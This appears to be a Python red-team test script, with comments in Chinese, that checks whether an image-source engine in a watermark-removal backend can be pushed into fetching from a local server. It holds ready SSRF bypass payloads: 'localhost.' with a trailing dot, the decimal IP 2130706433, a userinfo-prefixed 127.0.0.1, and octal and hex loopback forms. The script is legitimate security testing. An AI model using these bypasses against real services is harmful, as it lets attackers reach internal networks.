# -*- coding: utf-8 -*-
"""红队 SSRF 端到端：证明 execute() 会对放行的 localhost. 真实发起内网图片下载。"""
import sys, threading, socketserver, http.server
from unittest import mock
sys.path.insert(0, r"D:/去水印/05_后端引擎")
from engines.source_engine import SourceEngine
from pipeline.context import ProcessContext

PORT=18994
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        b=b"\x89PNG\r\n\x1a\nFAKE"; self.send_response(200); self.send_header("Content-Length",str(len(b))); self.end_headers(); self.wfile.write(b)
    def log_message(self,*a): pass
srv=socketserver.TCPServer(("127.0.0.1",PORT),H)
threading.Thread(target=srv.serve_forever,daemon=True).start()

# 解析服务返回"公网样式"但 host 带尾点指向本机；观察 execute 是否下载
attacks = {
  "localhost-trailing-dot": f"http://localhost.:{PORT}/secret.jpg",
  "decimal-ip": f"http://2130706433:{PORT}/secret.jpg",
  "userinfo-at-localhost-dot": f"http://cdn@127.0.0.1:{PORT}/secret.jpg",
}
for name, url in attacks.items():
    payload={"code":200,"data":{"images":[{"url":url}]}}
    calls=[]
    def fake_get(target, *a, **kw):
        calls.append(target)
        # 第一次是解析服务请求；后续是对资源地址的真实下载
        if "parse.test" in target or "url=" in str(kw.get("params")):
            return mock.Mock(status_code=200, json=lambda: payload)
        # 真实下载：走真实 requests（无代理）
        import requests as rq
        s=rq.Session(); s.trust_env=False
        return s.get(target, timeout=3)
    with mock.patch("engines.source_engine.requests.get", side_effect=fake_get):
        try:
            ctx=ProcessContext(source_url="https://www.xiaohongshu.com/explore/abc", authorized=True)
            SourceEngine("http://parse.test").execute(ctx)
            outcome="执行成功(未报错)"
        except Exception as e:
            outcome=f"异常 {type(e).__name__}: {str(e)[:90]}"
    print(f"[{name}] url={url}")
    print(f"   execute 发起的请求序列: {calls}")
    print(f"   结果: {outcome}")
    print()

srv.shutdown()

# getaddrinfo 行为（判断十进制/八进制 IP 是否可解析为本机）
import socket
print("[DNS 解析行为]")
for h in ["localhost.", "localhost", "2130706433", "0177.0.0.1", "0x7f000001", "127.1", "127.0.0.1."]:
    try:
        print(f"  {h:16s} -> {socket.getaddrinfo(h,80,type=socket.SOCK_STREAM)[0][4][0]}")
    except Exception as e:
        print(f"  {h:16s} -> ERR {type(e).__name__}")
